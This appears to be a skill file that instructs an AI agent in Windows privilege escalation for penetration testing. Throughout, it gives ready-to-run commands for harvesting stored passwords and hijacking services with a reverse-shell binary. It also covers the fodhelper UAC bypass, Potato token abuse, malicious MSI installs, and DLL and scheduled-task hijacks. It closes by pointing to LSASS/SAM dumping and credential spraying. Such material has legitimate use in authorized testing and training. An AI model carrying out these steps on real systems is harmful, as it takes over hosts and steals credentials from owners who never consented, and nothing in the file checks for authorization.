---
name: windows-privesc-deepdive
description: Windows privilege escalation enumeration, service/UAC/token/DLL attacks
version: 0.1.0
author: 0xzyd
license: MIT
platforms: [linux, macos, windows]
tags: [windows, privesc, services, uac, tokens, dll-hijacking]
related_skills: [infra-pentest, network-pivot, password-attacks]
---

# Windows PrivEsc Deep Dive

## When to Use
- Shell on a Windows host as a low-priv user; need SYSTEM/admin.
- Post-exploitation after initial foothold (web shell, reverse shell, RDP as standard user).
- Related: infra-pentest for the wider host workflow, password-attacks for dumped hash reuse.

## Procedure

### 1. Fast triage (~2 min)
```
whoami /user /priv /groups
systeminfo | findstr /B /C:"OS" /C:"Host"
cmd /c net user && net localgroup administrators
```
Key privs: SeImpersonate, SeAssignPrimaryToken, SeDebug, SeBackup, SeTakeOwnership, SeLoadDriver. Any one changes the plan.

*Check:* `whoami /priv` captured raw; if SeImpersonate is enabled, jump to step 5.

### 2. Enumeration
- winPEAS: `winpeas.exe log=winpeas.txt` — services, registry autologon, AlwaysInstallElevated, tasks, file creds. Seatbelt: `Seatbelt.exe -group=system -group=services`.
- Autologon:
```
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultUserName
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword
```
- Cred backups: `dir /s *pass* *cred* *.config 2>nul`; unattend.xml, sysprep.inf, GPP cpassword (gpp-decrypt).
- LAPS installed → the play is reading `ms-Mcs-AdmPwd` via LDAP (needs a user with that read ACL), not local cred hunting.

*Check:* winPEAS log has "Service" + "Registry" sections; re-confirm each finding with the native command before exploiting.

### 3. Service misconfigurations
```
wmic service get name,pathname,startmode | findstr /i /v "system32" | findstr /i "auto"
icacls "C:\path\to\service.exe"                       # writable binary → replace it
accesschk.exe /accepteula -uwcqv <user> *             # services you can reconfigure
accesschk.exe /accepteula -quvw "C:\Program Files\Vendor App"
sc config <svc> binPath= "cmd.exe /c C:\Users\you\rev.exe"
sc stop <svc> && sc start <svc>
```
Unquoted path with a space (`C:\Program Files\Vendor App\svc.exe`): drop exe at the writable segment (`C:\Program.exe`), restart service or reboot (check startmode first).

*Check:* `sc qc <svc>` shows your binPath before start; `whoami` after service start.

### 4. UAC bypass (medium → high integrity)
- fodhelper: write `HKCU\Software\Classes\ms-settings\Shell\Open\command` = your cmd, empty `DelegateExecute`, run `fodhelper.exe`. computerdefaults: same keys + `ComputerDefaults.exe`.
- Requirements: medium integrity (`whoami /groups` shows S-1-16-8192), user in local Administrators, `ConsentPromptBehaviorAdmin` = 0x5 (default). If raised (0x2), fodhelper fails — pivot to steps 3/5.

*Check:* after the autoelevate binary runs, `whoami /groups | findstr "12288"` (high-integrity SID).

### 5. Token abuse — SeImpersonate / SeAssignPrimaryToken
Service accounts (IIS AppPool, MSSQL) hold these. Potato family by OS: JuicyPotato (Server 2016 / pre-17763), PrintSpoofer or RoguePotato (2019/2022, Win10/11), GodPotato (fully patched, needs .NET ≥2.0). Run from the service-account shell:
```
PrintSpoofer.exe -i -c cmd.exe
JuicyPotato.exe -l 1337 -p cmd.exe -t * -c {CLSID}
```

*Check:* spawned process runs `whoami` → `nt authority\system`.

### 6. AlwaysInstallElevated, scheduled tasks, DLL hijacking
- Both keys must be `0x1`, then `msiexec /q /i rev.msi` (msfvenom -f msi):
```
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```
- Scheduled tasks: `schtasks /query /fo LIST /v` + `icacls` on task binaries; SYSTEM task with writable binary → replace, `schtasks /run /tn <task>`.
- DLL hijacking: find missing DLLs (Procmon: NAME NOT FOUND, .dll; or Seatbelt windows group); find writable PATH dirs (`icacls C:\` per dir); build proxy DLL exporting the target's exports (dumpbin /exports) in the app dir, launch host app.

*Check:* msi/task spawns SYSTEM shell; `accesschk.exe -accepteula -wus <user> C:\` confirms the hijack dir.

## Pitfalls
- Defender kills winPEAS, Potatoes, msfvenom payloads — check `Get-WinEvent -LogName "Microsoft-Windows-Windows Defender/Operational"` before assuming the technique failed; detection ≠ failure.
- `sc config` fails with "Access denied" if you only hold START/STOP rights — accesschk `-uwcqv` distinguishes full reconfigure rights.
- JuicyPotato fails on ≥Server 2019 build 17763+; wrong CLSID also fails silently — pick a CLSID matching the OS.
- fodhelper needs `DelegateExecute` present and empty; wrong value opens the Settings GUI instead of executing.
- 32-bit process on 64-bit OS hides real privs and misreads registry (WOW6432Node) — use native 64-bit or SysNative.
- Unquoted-path privesc waits on service restart/reboot — check startmode before choosing it.

## Verification (MANDATORY)
1. Fresh reproduce: rerun the enumeration chain from a clean shell; the finding (priv enabled, key 0x1, writable ACL, missing DLL) must appear in fresh raw output. Exploit only the confirmed path, then capture `whoami` → SYSTEM (or S-1-16-12288 for UAC).
2. Negative control: on a session where the condition is absent (priv disabled, key 0x0, accesschk denied), run the same exploit and record that it does not elevate — proving the technique depends on the finding.
3. Artifact check within 60s: dropped binary path (`icacls`/`dir`), registry keys (`reg query`), service binPath (`sc qc`) all exist as claimed; clean up temp files and restore modified binPath/registry where feasible.
4. Verdict: CONFIRMED only if fresh elevate output + artifact check pass; REJECTED anything that only worked from cached tests — delete rejected artifacts and re-verify the claimed path.

## Handoff
- infra-pentest: fold the host into the broader network posture and its service/cred workflow.
- network-pivot: use the escalated host as a pivot/staging box (socks, portfwd).
- password-attacks: dump SAM/LSASS post-SYSTEM (secretsdump.py, mimikatz) and spray recovered creds.
- bug-bounty-reporting: package a program-mapped finding as a report there.
